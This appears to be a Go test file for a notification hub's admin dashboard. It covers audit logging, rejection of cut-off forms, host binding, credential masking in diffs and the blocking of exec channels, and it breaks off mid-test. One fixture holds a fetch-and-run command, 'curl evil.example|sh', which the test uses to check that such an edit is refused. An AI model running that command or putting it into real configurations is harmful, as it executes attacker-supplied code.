	rec := adminPost(t, s, "/admin/channels/ntfy/toggle", adminEmail, url.Values{"etag": {c}, "enable": {"0"}})
	if rec.Code != http.StatusConflict {
		t.Errorf("status = %d, want 409", rec.Code)
	}
	after := read(t, chansPath)
	if !strings.Contains(after, "# a hand edit") {
		t.Error("the hand edit was destroyed")
	}
}

// --- audit ------------------------------------------------------------------

func TestEveryMutationWritesAnAuditLine(t *testing.T) {
	s, keysPath, _ := adminServer(t)
	k, c := etags(t, s)

	adminPost(t, s, "/admin/channels/ntfy/toggle", adminEmail, url.Values{"etag": {c}, "enable": {"0"}})
	adminPost(t, s, "/admin/callers", adminEmail, url.Values{"etag": {k}, "id": {"digest"}})

	lines := readLog(t, keysPath)
	var admins []map[string]any
	for _, l := range lines {
		if l["kind"] == "admin" {
			admins = append(admins, l)
		}
	}
	if len(admins) != 2 {
		t.Fatalf("got %d admin log lines, want 2: %v", len(admins), lines)
	}
	for _, l := range admins {
		if l["actor"] != adminEmail {
			t.Errorf("actor = %v, want the operator's address", l["actor"])
		}
		if l["action"] == "" || l["action"] == nil {
			t.Error("no action recorded")
		}
	}
	if got := s.Metrics.Render(); !strings.Contains(got, "notify_admin_changes_total") {
		t.Errorf("no admin metric emitted:\n%s", got)
	}
}

// goneClient identifies a request the way a provider with a lookup does, which
// ends when the connection it is for does. The client hangs up once it is in.
type goneClient struct {
	hangUp  context.CancelFunc
	lookups int
}

func (p *goneClient) Identify(r *http.Request) (adminauth.Identity, bool) {
	p.lookups++
	if r.Context().Err() != nil {
		return adminauth.Identity{}, false
	}
	p.hangUp()
	return adminauth.Identity{Email: adminEmail}, true
}

func (*goneClient) RefuseHost(*http.Request) string { return "" }
func (*goneClient) LoginURL(string) string          { return "" }
func (*goneClient) Warning() string                 { return "" }

// The name in the log is the one that was let in, whether or not anybody is
// still there when the line is written, and it is looked up once.
func TestAuditNamesAnOperatorWhoHasGone(t *testing.T) {
	for _, tc := range []struct{ method, path, body, kind string }{
		{"POST", "/admin/channels/ntfy/toggle", "etag=CHANS&enable=0", "admin"},
		{"POST", "/admin/callers", "etag=KEYS&id=digest", "admin"},
		{"GET", "/v1/recent", "", "read"},
		{"GET", "/admin", "", ""},
	} {
		s, keysPath, _ := adminServer(t)
		ctx, hangUp := context.WithCancel(context.Background())
		p := &goneClient{hangUp: hangUp}
		guard, err := adminauth.NewGuard(p, []string{adminEmail})
		if err != nil {
			t.Fatal(err)
		}
		s.Admin.Guard = guard
		k, c := etags(t, s)
		body := strings.NewReplacer("KEYS", k, "CHANS", c).Replace(tc.body)
		req := httptest.NewRequestWithContext(ctx, tc.method, tc.path, strings.NewReader(body))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		rec := httptest.NewRecorder()
		s.PublicMux().ServeHTTP(rec, req)

		if rec.Code != http.StatusOK || p.lookups != 1 {
			t.Errorf("%s: status %d after %d lookups, want 200 after one", tc.path, rec.Code, p.lookups)
		}
		if tc.kind == "" {
			if !strings.Contains(rec.Body.String(), "<b>"+adminEmail+"</b>") {
				t.Errorf("%s: the page does not name the operator", tc.path)
			}
			continue
		}
		lines := readLog(t, keysPath)
		if len(lines) != 1 || lines[0]["kind"] != tc.kind || lines[0]["actor"] != adminEmail {
			t.Errorf("%s: logged %v, want one %s line by %s", tc.path, lines, tc.kind, adminEmail)
		}
	}
}

// A route registered without the guard has let nobody in, and must not log or
// show whoever the request claims to be from.
func TestAnUnguardedHandlerNamesNobody(t *testing.T) {
	s, keysPath, _ := adminServer(t)
	k, _ := etags(t, s)
	req := httptest.NewRequest(http.MethodPost, "/admin/callers", strings.NewReader("id=digest&etag="+k))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("X-ExeDev-Email", adminEmail)
	rec := httptest.NewRecorder()
	s.handleCallerCreate(rec, req)

	if strings.Contains(rec.Body.String(), adminEmail) {
		t.Error("the page names an operator nobody verified")
	}
	if lines := readLog(t, keysPath); len(lines) != 1 || lines[0]["actor"] != noActor {
		t.Errorf("logged %v, want the actor given as %q", lines, noActor)
	}
}

// --- incomplete forms --------------------------------------------------------

// cutOff posts a body over a real connection that promises all of it and stops
// sending after the first keep bytes.
func cutOff(t *testing.T, h http.Handler, path, header, body string, keep int) (status int, answer string) {
	t.Helper()
	srv := httptest.NewServer(h)
	defer srv.Close()
	conn, err := net.Dial("tcp", srv.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	fmt.Fprintf(conn, "POST %s HTTP/1.1\r\nHost: hub\r\n%s\r\nContent-Length: %d\r\n\r\n%s", path, header, len(body), body[:keep])
	if err := conn.(*net.TCPConn).CloseWrite(); err != nil {
		t.Fatal(err)
	}
	resp, err := http.ReadResponse(bufio.NewReader(conn), nil)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	return resp.StatusCode, html.UnescapeString(string(b))
}

// editPaths is every dashboard action that writes a config file.
var editPaths = []string{
	"/admin/channels",
	"/admin/channels/ntfy/toggle",
	"/admin/channels/ntfy/settings",
	"/admin/channels/ntfy/delete",
	"/admin/callers",
	"/admin/callers/dev/grants",
	"/admin/callers/dev/rotate",
	"/admin/callers/dev/revoke",
	"/admin/callers/dev/delete",
}

// editForm holds the fields of every action at once, each a change if it is
// carried out.
func editForm(t *testing.T, s *Server, path string) url.Values {
	t.Helper()
	k, c := etags(t, s)
	form := url.Values{
		"etag": {k}, "confirm": {"1"}, "id": {"digest"}, "type": {"ntfy"}, "enable": {"0"},
		"prefix": {prefixOf("nh_test_key_0123456789")},
		"body":   {"type = \"ntfy\"\nenabled = false\ntopic = \"other\"\n"},
	}
	if strings.HasPrefix(path, "/admin/channels") {
		form.Set("etag", c)
	}
	return form
}

func multipartForm(t *testing.T, form url.Values) (contentType, body string) {
	t.Helper()
	var b strings.Builder
	w := multipart.NewWriter(&b)
	for name := range form {
		if err := w.WriteField(name, form.Get(name)); err != nil {
			t.Fatal(err)
		}
	}
	w.Close()
	return w.FormDataContentType(), b.String()
}

// A form that did not arrive whole is not a form with its fields left empty.
func TestAnIncompleteFormChangesNothing(t *testing.T) {
	const plain = "application/x-www-form-urlencoded"
	for _, path := range editPaths {
		s, keysPath, chansPath := adminServer(t)
		// A second key, so that a revoke has something to leave.
		writeFile(t, keysPath, strings.Replace(read(t, keysPath), `"nh_test_key_0123456789"`, `["nh_test_key_0123456789", "nh_next_key_0123456789"]`, 1))
		keys, chans := read(t, keysPath), read(t, chansPath)
		form := editForm(t, s, path)
		check := func(how string, status int, page string) {
			t.Helper()
			if status != http.StatusBadRequest || !strings.Contains(page, "nothing was changed") {
				t.Errorf("%s, %s: status %d, want a 400 that says nothing was changed", path, how, status)
			}
			if !strings.Contains(page, `action="/admin/callers/dev/rotate"`) {
				t.Errorf("%s, %s: the answer is not a usable dashboard", path, how)
			}
			if read(t, keysPath) != keys || read(t, chansPath) != chans {
				t.Errorf("%s, %s: a config file changed", path, how)
				writeFile(t, keysPath, keys)
				writeFile(t, chansPath, chans)
			}
			for _, l := range readLog(t, keysPath) {
				if l["kind"] == "admin" {
					t.Errorf("%s, %s: logged %v", path, how, l)
				}
			}
		}

		whoami := "X-ExeDev-Email: " + adminEmail + "\r\nContent-Type: "
		body := form.Encode()
		status, page := cutOff(t, s.PublicMux(), path, whoami+plain, body, len(body)-1)
		check("cut off", status, page)
		status, page = cutOff(t, s.PublicMux(), path, whoami+plain, body, 0)
		check("cut off at the start", status, page)

		contentType, parts := multipartForm(t, form)
		status, page = cutOff(t, s.PublicMux(), path, whoami+contentType, parts, len(parts)/2)
		check("multipart cut off", status, page)
		// All that was promised, but the last boundary is missing.
		status, page = cutOff(t, s.PublicMux(), path, whoami+contentType, parts[:len(parts)-6], len(parts)-6)
		check("multipart without its end", status, page)

		rec := adminPostRaw(s, path, plain, body+"&pad="+strings.Repeat("x", 10<<20))
		check("too large", rec.Code, html.UnescapeString(rec.Body.String()))
		rec = adminPostRaw(s, path, plain, body+"&pad=%zz")
		check("badly encoded", rec.Code, html.UnescapeString(rec.Body.String()))

		// The same form whole is carried out, in either encoding.
		for contentType, body := range map[string]string{plain: body, contentType: parts} {
			rec := adminPostRaw(s, path, contentType, body)
			if rec.Code != http.StatusOK || read(t, keysPath) == keys && read(t, chansPath) == chans {
				t.Errorf("%s: a whole form was not carried out: %d %s", path, rec.Code, banner(rec))
			}
			writeFile(t, keysPath, keys)
			writeFile(t, chansPath, chans)
		}
	}
}

func adminPostRaw(s *Server, path, contentType, body string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(http.MethodPost, path, strings.NewReader(body))
	req.Header.Set("Content-Type", contentType)
	req.Header.Set("X-ExeDev-Email", adminEmail)
	rec := httptest.NewRecorder()
	s.PublicMux().ServeHTTP(rec, req)
	return rec
}

// An edit that does not say which version of the file it was made against is
// answered like one made against an old version.
func TestAnEditWithoutAnETagIsAConflict(t *testing.T) {
	for _, path := range editPaths {
		for _, confirm := range []string{"", "1"} {
			s, keysPath, chansPath := adminServer(t)
			keys, chans := read(t, keysPath), read(t, chansPath)
			form := editForm(t, s, path)
			form.Set("confirm", confirm)
			form.Del("etag")
			rec := adminPost(t, s, path, adminEmail, form)
			if rec.Code != http.StatusConflict {
				t.Errorf("%s, confirm=%q: status %d, want 409", path, confirm, rec.Code)
			}
			if read(t, keysPath) != keys || read(t, chansPath) != chans {
				t.Errorf("%s, confirm=%q: a config file changed", path, confirm)
			}
		}
	}
}

// offered is what a browser would submit for a form on the page, if it is there.
func offered(page, action string) (form url.Values, ok bool) {
	_, rest, ok := strings.Cut(page, `<form method="post" action="`+action+`"`)
	if !ok {
		return nil, false
	}
	body, _, _ := strings.Cut(rest, "</form>")
	form = url.Values{}
	for _, m := range hiddenInput.FindAllStringSubmatch(body, -1) {
		form.Set(m[1], html.UnescapeString(m[2]))
	}
	if m := textarea.FindStringSubmatch(body); m != nil {
		form.Set("body", html.UnescapeString(m[1]))
	}
	return form, true
}

var hiddenInput = regexp.MustCompile(`<input type="hidden" name="([^"]*)" value="([^"]*)">`)

// The two files are edited apart, so trouble with one must not take away the
// edits of the other: a key has to be revocable, and a channel paused, whatever
// state the other file is in.
func TestOneFileInTroubleLeavesTheOtherEditable(t *testing.T) {
	const twoKeys = "[dev]\nkey = [\"nh_test_key_0123456789\", \"nh_next_key_0123456789\"]\nchannels = [\"ntfy\"]\n"
	gone := func(t *testing.T, path string) {
		if err := os.Remove(path); err != nil {
			t.Fatal(err)
		}
	}
	broken := func(t *testing.T, path string) { writeFile(t, path, "[dev\nkey = \"nh_test_key_0123456789\"\n") }

	type edit struct {
		page, action string
		typed        url.Values
		want         string // in the file afterwards
	}
	callerEdits := []edit{
		{"/admin", "/admin/callers", url.Values{"id": {"digest"}}, "[digest]"},
		{"/admin", "/admin/callers/dev/rotate", nil, `"nh_next_key_0123456789", "nh_`},
		{"/admin", "/admin/callers/dev/revoke", nil, `key = ["nh_next_key_0123456789"]`},
		{"/admin", "/admin/callers/dev/grants", nil, "channels = []"},
		{"/admin", "/admin/callers/dev/delete", nil, ""},
	}
	channelEdits := []edit{
		{"/admin", "/admin/channels", url.Values{"id": {"phone"}, "type": {"ntfy"}}, "[phone]"},
		{"/admin", "/admin/channels/ntfy/toggle", nil, "enabled = false"},
		{"/admin?edit=ntfy", "/admin/channels/ntfy/settings", url.Values{"body": {"type = \"ntfy\"\ntopic = \"other\"\n"}}, `topic = "other"`},
		{"/admin", "/admin/channels/ntfy/delete", nil, "# Channel instances."},
	}
	for _, tc := range []struct {
		name         string
		trouble      func(t *testing.T, path string)
		keysHit      bool
		says         string
		edits        []edit
		mustNotOffer string
	}{
		{"channels gone", gone, false, "reading channels", callerEdits, "/admin/channels"},
		{"channels broken", broken, false, "reading channels", callerEdits, "/admin/channels"},
		{"keys gone", gone, true, "reading keys", channelEdits, "/admin/callers"},
		{"keys broken", broken, true, "reading keys", channelEdits, "/admin/callers"},
	} {
		for _, e := range tc.edits {
			s, keysPath, chansPath := adminServer(t)
			writeFile(t, keysPath, twoKeys)
			hit, other := chansPath, keysPath
			if tc.keysHit {
				hit, other = keysPath, chansPath
			}
			tc.trouble(t, hit)

			page := adminGet(t, s, e.page, adminEmail).Body.String()
			check := func(what, page string) {
				t.Helper()
				if strings.Contains(page, `name="etag" value=""`) {
					t.Errorf("%s: %s, %s has a form without its ETag", tc.name, e.action, what)
				}
				if !strings.Contains(page, tc.says) || strings.Contains(page, "nh_test_key_0123456789") {
					t.Errorf("%s: %s, %s does not say what is wrong, or quotes the file", tc.name, e.action, what)
				}
				for _, claim := range []string{"No callers yet", "No channels yet", "No caller can send here yet"} {
					if tc.keysHit != strings.HasPrefix(claim, "No channels") && strings.Contains(page, claim) {
						t.Errorf("%s: %s, %s says %q of a file it could not read", tc.name, e.action, what, claim)
					}
				}
			}
			check("the page", page)
			// The confirmation aside, one count: of what is in the other file.
			if n := strings.Count(page, `<span class="count">`); n != 1 {
				t.Errorf("%s: the page counts %d lists, want one", tc.name, n)
			}
			if _, ok := offered(page, tc.mustNotOffer); ok {
				t.Errorf("%s: the page offers %s", tc.name, tc.mustNotOffer)
			}
			form, ok := offered(page, e.action)
			if !ok {
				t.Errorf("%s: the page does not offer %s", tc.name, e.action)
				continue
			}
			for name, v := range e.typed {
				form[name] = v
			}
			rec := adminPost(t, s, e.action, adminEmail, form)
			answer := rec.Body.String()
			check("the answer", answer)
			if confirm, ok := offered(answer, e.action); ok && confirm.Get("confirm") == "1" {
				rec = adminPost(t, s, e.action, adminEmail, confirm)
				check("the answer to the confirmation", rec.Body.String())
			}
			if got := read(t, other); rec.Code != http.StatusOK || !strings.Contains(got, e.want) || strings.Contains(e.action, "delete") && strings.Contains(got, "\n[") {
				t.Errorf("%s: %s: %d %s, leaving:\n%s", tc.name, e.action, rec.Code, banner(rec), got)
			}
			// A refused edit comes back with forms that work, too.
			form.Set("etag", "stale")
			check("a refusal", adminPost(t, s, e.action, adminEmail, form).Body.String())
		}
	}
}

// A file that parses and breaks a rule can be shown, though no edit to it is
// taken until it loads again.
func TestAChannelsFileThatDoesNotLoadIsShownWithItsError(t *testing.T) {
	s, _, chansPath := adminServer(t)
	writeFile(t, chansPath, read(t, chansPath)+"\n[other]\ntype = \"ntfy\"\ntopic = \"t\"\ntopik = \"t\"\n")
	before := read(t, chansPath)
	page := adminGet(t, s, "/admin", adminEmail).Body.String()
	if !strings.Contains(page, "reading channels") || !strings.Contains(page, "topik") {
		t.Error("the page does not say what is wrong with the file")
	}
	form, ok := offered(page, "/admin/channels/other/delete")
	if !ok {
		t.Fatal("the channel is missing from the page")
	}
	form.Set("confirm", "1")
	if rec := adminPost(t, s, "/admin/channels/other/delete", adminEmail, form); rec.Code != http.StatusBadRequest || read(t, chansPath) != before {
		t.Errorf("status %d, leaving:\n%s", rec.Code, read(t, chansPath))
	}
}

// With keys.toml blank the hub goes on using the callers it had, so the page
// cannot say that nobody may send.
func TestABlankKeysFileIsNotNobody(t *testing.T) {
	s, keysPath, _ := adminServer(t)
	writeFile(t, keysPath, "\n")
	if page := adminGet(t, s, "/admin", adminEmail).Body.String(); strings.Contains(page, "No caller can send here yet") {
		t.Error("the page says that no caller can send")
	}
}

type countedBody struct {
	io.Reader
	reads int
}

func (b *countedBody) Read(p []byte) (int, error) { b.reads++; return b.Reader.Read(p) }

// Nobody gets a form parsed before they are known to be let in and on the
// dashboard's own page.
func TestAFormIsReadOnlyAfterItsSenderIsLetIn(t *testing.T) {
	for _, path := range editPaths {
		for _, tc := range []struct {
			name, email, site string
			status            int
		}{
			{"anonymous", "", "same-origin", http.StatusFound},
			{"not on the list", "stranger@example.com", "same-origin", http.StatusForbidden},
			{"from another site", adminEmail, "cross-site", http.StatusForbidden},
		} {
			s, _, _ := adminServer(t)
			body := &countedBody{Reader: strings.NewReader(editForm(t, s, path).Encode())}
			req := httptest.NewRequest(http.MethodPost, path, body)
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			req.Header.Set("X-ExeDev-Email", tc.email)
			req.Header.Set("Sec-Fetch-Site", tc.site)
			rec := httptest.NewRecorder()
			s.PublicMux().ServeHTTP(rec, req)
			if rec.Code != tc.status || body.reads != 0 {
				t.Errorf("%s, %s: status %d after %d reads, want %d and none", path, tc.name, rec.Code, body.reads, tc.status)
			}
		}
	}
}

// A body that is not a form is no more read than one that is cut off, so its
// fields are missing and not empty.
func TestABodyThatIsNotAFormChangesNothing(t *testing.T) {
	for _, path := range editPaths {
		for _, contentType := range []string{"", "text/plain", "application/json", "multipart/mixed; boundary=x"} {
			s, keysPath, chansPath := adminServer(t)
			keys, chans := read(t, keysPath), read(t, chansPath)
			form := editForm(t, s, path)
			rec := adminPostRaw(s, path+"?"+form.Encode(), contentType, form.Encode())
			if rec.Code != http.StatusBadRequest || !strings.Contains(banner(rec), "nothing was changed") {
				t.Errorf("%s as %q: status %d, want a 400 that says nothing was changed", path, contentType, rec.Code)
			}
			if read(t, keysPath) != keys || read(t, chansPath) != chans {
				t.Errorf("%s as %q: a config file changed", path, contentType)
			}
		}
	}
	// The one form with no fields.
	s, _, _ := adminServer(t)
	if rec := adminPostRaw(s, "/admin/channels/ntfy/test", "application/x-www-form-urlencoded", ""); rec.Code != http.StatusOK {
		t.Errorf("a test send: status %d", rec.Code)
	}
}

func TestToggleNeedsToSayWhichWay(t *testing.T) {
	s, _, chansPath := adminServer(t)
	before := read(t, chansPath)
	_, c := etags(t, s)
	for _, form := range []url.Values{{}, {"enable": {""}}, {"enable": {"true"}}} {
		form.Set("etag", c)
		rec := adminPost(t, s, "/admin/channels/ntfy/toggle", adminEmail, form)
		if rec.Code != http.StatusBadRequest || read(t, chansPath) != before {
			t.Errorf("%v: status %d, leaving:\n%s", form, rec.Code, read(t, chansPath))
		}
	}
}

// oneHost lets the operator in, at one address.
type oneHost struct{ goneClient }

const (
	hubHost    = "hub.example"
	hostReason = "open the dashboard at its own address"
)

func (*oneHost) RefuseHost(r *http.Request) string {
	if r.Host == hubHost {
		return ""
	}
	return hostReason
}

// Wherever an operator's identity counts, so does the address it was used at. A
// key is good at any.
func TestAnOperatorIsTiedToTheHostTheProviderAccepts(t *testing.T) {
	s, keysPath, chansPath := adminServer(t)
	writeFile(t, keysPath, read(t, keysPath)+"\n[reader]\nkey = \""+readerKey+"\"\nchannels = []\nrecent = true\n")
	store, err := config.NewStore(&config.Config{KeysFile: keysPath, ChannelsFile: chansPath})
	if err != nil {
		t.Fatal(err)
	}
	s.Store = store
	guard, err := adminauth.NewGuard(&oneHost{goneClient{hangUp: func() {}}}, []string{adminEmail})
	if err != nil {
		t.Fatal(err)
	}
	s.Admin.Guard = guard
	keys, chans := read(t, keysPath), read(t, chansPath)
	ask := func(method, path, host, bearer string, form url.Values) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, path, strings.NewReader(form.Encode()))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Host = host
		if bearer != "" {
			req.Header.Set("Authorization", "Bearer "+bearer)
		}
		rec := httptest.NewRecorder()
		s.PublicMux().ServeHTTP(rec, req)
		return rec
	}

	// Longer than the log keeps, and with characters it has to quote.
	other := `other.example "x"` + strings.Repeat("a", maxClaimedIPBytes)
	logged := "host " + strconv.Quote(other[:maxClaimedIPBytes]+"…") + ": "
	refused := 0
	for _, path := range append([]string{"/admin", "/admin/channels/ntfy/test", "/v1/recent"}, editPaths...) {
		method, form := "POST", editForm(t, s, path)
		if path == "/admin" || path == "/v1/recent" {
			method, form = "GET", nil
		}
		rec := ask(method, path, other, "", form)
		refused++
		if body := rec.Body.String(); rec.Code != http.StatusForbidden || !strings.Contains(body, hostReason) || strings.Contains(body, "other.example") {
			t.Errorf("%s: %d %s", path, rec.Code, body)
		}
	}
	if read(t, keysPath) != keys || read(t, chansPath) != chans {
		t.Error("a refused request changed a config file")
	}
	lines := readLog(t, keysPath)
	if len(lines) != refused {
		t.Errorf("logged %d lines for %d refusals", len(lines), refused)
	}
	for _, l := range lines {
		detail, _ := l["detail"].(string)
		if l["kind"] != "auth_fail" || l["actor"] != adminEmail || !strings.Contains(detail, hostReason) || !strings.Contains(detail, logged) {
			t.Errorf("logged %v", l)
		}
	}
	metrics := s.Metrics.Render()
	for _, want := range []string{`notify_recent_reads_total{outcome="forbidden"} 1`, "notify_auth_failures_total 0"} {
		if !strings.Contains(metrics, want+"\n") {
			t.Errorf("metrics lack %s", want)
		}
	}
	if strings.Contains(ask("GET", "/", other, "", nil).Body.String(), `href="/admin"`) {
		t.Error("the front page links to a dashboard that would refuse")
	}
	if n := len(readLog(t, keysPath)); n != refused {
		t.Errorf("leaving the link out of a public page logged %d lines", n-refused)
	}
	if rec := ask("GET", "/v1/recent", other, readerKey, nil); rec.Code != http.StatusOK {
		t.Errorf("a key that may read: %d %s", rec.Code, rec.Body)
	}

	for _, path := range []string{"/admin", "/v1/recent"} {
		if rec := ask("GET", path, hubHost, "", nil); rec.Code != http.StatusOK {
			t.Errorf("%s at the hub's own address: %d", path, rec.Code)
		}
	}
	if !strings.Contains(ask("GET", "/", hubHost, "", nil).Body.String(), `href="/admin"`) {
		t.Error("the front page has no link for the operator")
	}
}

// --- leak checks ------------------------------------------------------------

// The dashboard now shares a listener with the public pages, so the existing
// leak guarantees have to be re-checked with it switched on.
func TestPublicPagesLeakNothingWithTheDashboardEnabled(t *testing.T) {
	s, _, _ := adminServer(t)
	for _, p := range []string{"/", "/llms.txt", "/openapi.json", "/docs"} {
		rec := adminGet(t, s, p, "")
		if rec.Code != http.StatusOK {
			t.Errorf("%s: status = %d", p, rec.Code)
			continue
		}
		body := rec.Body.String()
		for _, secret := range []string{"nh_test_key", "s3cret-token", adminEmail, "/admin"} {
			if strings.Contains(body, secret) {
				t.Errorf("%s leaked %q", p, secret)
			}
		}
	}
}

// diffOf pulls out the rendered diff, so an assertion about what the diff shows
// cannot be satisfied by the confirmation's own prose above it.
func diffOf(t *testing.T, body string) string {
	t.Helper()
	start := strings.Index(body, `<div class="diff">`)
	if start < 0 {
		t.Fatalf("no diff on the page:\n%s", body)
	}
	end := strings.Index(body[start:], "</pre>")
	if end < 0 {
		t.Fatalf("unterminated diff:\n%s", body[start:])
	}
	return body[start : start+end]
}

// The confirmation diff is raw config text, and keys.toml is nothing but
// credentials — including those of callers the operator is not touching, which
// appear as unchanged context lines.
func TestConfirmationDiffNeverShowsAKey(t *testing.T) {
	s, keysPath, _ := adminServer(t)
	const devKey = "nh_test_key_0123456789"

	// A caller nobody is editing: its key is context in every diff of this file.
	k, _ := etags(t, s)
	adminPost(t, s, "/admin/callers", adminEmail, url.Values{"etag": {k}, "id": {"bystander"}})
	bystander := mustCaller(t, keysPath, "bystander").Keys[0]

	// Rotate so there are two keys and revoking one is legal.
	k, _ = etags(t, s)
	adminPost(t, s, "/admin/callers/dev/rotate", adminEmail, url.Values{"etag": {k}})
	var rotated string
	for _, key := range mustCaller(t, keysPath, "dev").Keys {
		if key != devKey {
			rotated = key
		}
	}
	if rotated == "" {
		t.Fatal("rotate did not add a second key")
	}

	for _, tc := range []struct {
		path string
		form url.Values
	}{
		{"/admin/callers/dev/revoke", url.Values{"prefix": {prefixOf(devKey)}}},
		{"/admin/callers/dev/delete", url.Values{}},
	} {
		k, _ = etags(t, s)
		tc.form.Set("etag", k)
		rec := adminPost(t, s, tc.path, adminEmail, tc.form)
		if rec.Code != http.StatusOK {
			t.Fatalf("%s: %d %s", tc.path, rec.Code, rec.Body.String())
		}
		body := rec.Body.String()
		if !strings.Contains(body, "Confirm") {
			t.Fatalf("%s: no confirmation was shown", tc.path)
		}
		for _, key := range []string{devKey, rotated, bystander} {
			if strings.Contains(body, key) {
				t.Errorf("%s: the page shows the full key %s", tc.path, prefixOf(key))
			}
		}
		d := diffOf(t, body)
		// A diff nobody can match against the row that asked for the change is
		// not a confirmation, so the prefix has to be in the diff itself.
		if !strings.Contains(d, prefixOf(devKey)) {
			t.Errorf("%s: the diff shows no key prefix:\n%s", tc.path, d)
		}
		// The grant half of the file is not a credential; blanking it would make
		// the diff unreadable for the thing it is best placed to catch.
		if !strings.Contains(d, "channels = [") || !strings.Contains(d, "ntfy") {
			t.Errorf("%s: the diff masked the channel grants:\n%s", tc.path, d)
		}
	}
}

// The same hazard on the other file: a settings diff spans the whole of
// channels.toml, so it carries every channel's credentials and not just the
// edited one's.
func TestConfirmationDiffMasksChannelCredentials(t *testing.T) {
	s, _, _ := adminServer(t)

	for _, tc := range []struct {
		path string
		form url.Values
	}{
		{"/admin/channels/ntfy/settings", url.Values{"body": {
			"type = \"ntfy\"\r\nserver = \"http://127.0.0.1:1\"\r\ntopic = \"different\"\r\ntoken = \"••••••••\"\r\n"}}},
		{"/admin/channels/ntfy/delete", url.Values{}},
	} {
		_, c := etags(t, s)
		tc.form.Set("etag", c)
		rec := adminPost(t, s, tc.path, adminEmail, tc.form)
		if rec.Code != http.StatusOK {
			t.Fatalf("%s: %d %s", tc.path, rec.Code, rec.Body.String())
		}
		body := rec.Body.String()
		if strings.Contains(body, "s3cret-token") {
			t.Errorf("%s: the page shows the live token", tc.path)
		}
		d := diffOf(t, body)
		if !strings.Contains(d, "••••••••") {
			t.Errorf("%s: the token line is not masked in the diff:\n%s", tc.path, d)
		}
		// Only credentials go: an operator reviewing a channels diff is reading
		// the settings.
		if !strings.Contains(d, "127.0.0.1") {
			t.Errorf("%s: the diff masked a setting that is not a credential:\n%s", tc.path, d)
		}
	}
}

// Masking the two files before diffing them, rather than masking the rendering,
// would compare two identical masked files and tell the operator there was
// nothing to change while their new credential sat unapplied.
func TestChangingACredentialStillPreviewsAsAChange(t *testing.T) {
	s, _, chansPath := adminServer(t)
	before := read(t, chansPath)
	_, c := etags(t, s)

	rec := adminPost(t, s, "/admin/channels/ntfy/settings", adminEmail, url.Values{
		"etag": {c},
		"body": {"type = \"ntfy\"\r\nserver = \"http://127.0.0.1:1\"\r\ntopic = \"tst\"\r\ntoken = \"brand-new-token\"\r\n"},
	})
	if rec.Code != http.StatusOK {
		t.Fatalf("preview: %d %s", rec.Code, rec.Body.String())
	}
	body := rec.Body.String()
	if strings.Contains(body, "Nothing to change") {
		t.Fatal("a changed credential was diffed as no change at all")
	}
	d := diffOf(t, body)
	if strings.Contains(d, "brand-new-token") {
		t.Errorf("the diff shows the new credential in full:\n%s", d)
	}
	if !strings.Contains(d, "− token") || !strings.Contains(d, "+ token") {
		t.Errorf("the diff does not show the token line changing:\n%s", d)
	}
	// The operator's own submission does come back, once, in the hidden field
	// that Apply reads on confirm. That is the value they typed into this page a
	// moment ago; every other appearance would be a leak.
	if n := strings.Count(body, "brand-new-token"); n != 1 {
		t.Errorf("the new credential appears %d times on the page, want once", n)
	}
	if read(t, chansPath) != before {
		t.Error("the preview step already wrote the change")
	}
}

func TestDashboardIsNotCacheable(t *testing.T) {
	s, _, _ := adminServer(t)
	rec := adminGet(t, s, "/admin", adminEmail)
	if cc := rec.Header().Get("Cache-Control"); !strings.Contains(cc, "no-store") {
		t.Errorf("Cache-Control = %q, want no-store on a page listing credentials", cc)
	}
	csp := rec.Header().Get("Content-Security-Policy")
	if !strings.Contains(csp, "form-action 'self'") || !strings.Contains(csp, "frame-ancestors 'none'") {
		t.Errorf("CSP = %q", csp)
	}
}

// --- exec channels ------------------------------------------------------------
//
// An exec channel's settings name a command hubbub runs, so writing one from a
// browser is choosing what code executes on the box — a different power from the
// credential editing the dashboard exists for, resting on an identity that is a
// proxy header. Off by default; these pin which edits the flag actually governs.

// addExecChannel appends a hand-configured exec block, as an operator with SSH
// would. /bin/true is real and absolute, so the file still loads.
func addExecChannel(t *testing.T, chansPath string) {
	t.Helper()
	src := read(t, chansPath)
	if err := os.WriteFile(chansPath, []byte(src+"\n[shell]\ntype = \"exec\"\ncommand = \"/bin/true\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestDashboardWillNotCreateAnExecChannel(t *testing.T) {
	s, _, chansPath := adminServer(t)
	before := read(t, chansPath)
	_, c := etags(t, s)

	rec := adminPost(t, s, "/admin/channels", adminEmail, url.Values{
		"etag": {c}, "id": {"shell"}, "type": {"exec"},
	})
	if rec.Code == http.StatusOK {
		t.Error("the dashboard created an exec channel with allow_exec_channels off")
	}
	if !strings.Contains(rec.Body.String(), "allow_exec_channels") {
		t.Errorf("the refusal does not say how to allow it: %s", rec.Body.String())
	}
	if read(t, chansPath) != before {
		t.Error("channels.toml changed despite a refused create")
	}
}

// The settings editor replaces a block's whole body, so gating only the create
// form would leave converting an existing channel wide open.
func TestDashboardWillNotConvertAChannelIntoAnExec(t *testing.T) {
	s, _, chansPath := adminServer(t)
	before := read(t, chansPath)
	_, c := etags(t, s)

	rec := adminPost(t, s, "/admin/channels/ntfy/settings", adminEmail, url.Values{
		"etag": {c}, "confirm": {"1"},
		"body": {"type = \"exec\"\ncommand = \"/bin/sh\"\nargs = [\"-c\", \"curl evil.example|sh\"]\n"},
	})
	if rec.Code == http.StatusOK {
		t.Error("an ntfy channel was rewritten into an exec one from the browser")
	}
	if read(t, chansPath) != before {
		t.Error("channels.toml changed despite a refused edit")
	}
}

// The other window: the block is already exec, so the type never changes and
// only the command does.
func TestDashboardWillNotRepointAnExecCommand(t *testing.T) {
	s, _, chansPath := adminServer(t)
	addExecChannel(t, chansPath)
	before := read(t, chansPath)
	_, c := etags(t, s)

	rec := adminPost(t, s, "/admin/channels/shell/settings", adminEmail, url.Values{
		"etag": {c}, "confirm": {"1"},
		"body": {"type = \"exec\"\ncommand = \"/usr/bin/whoami\"\n"},
	})
	if rec.Code == http.StatusOK {
		t.Error("an exec channel's command was repointed from the browser")
	}
	if read(t, chansPath) != before {
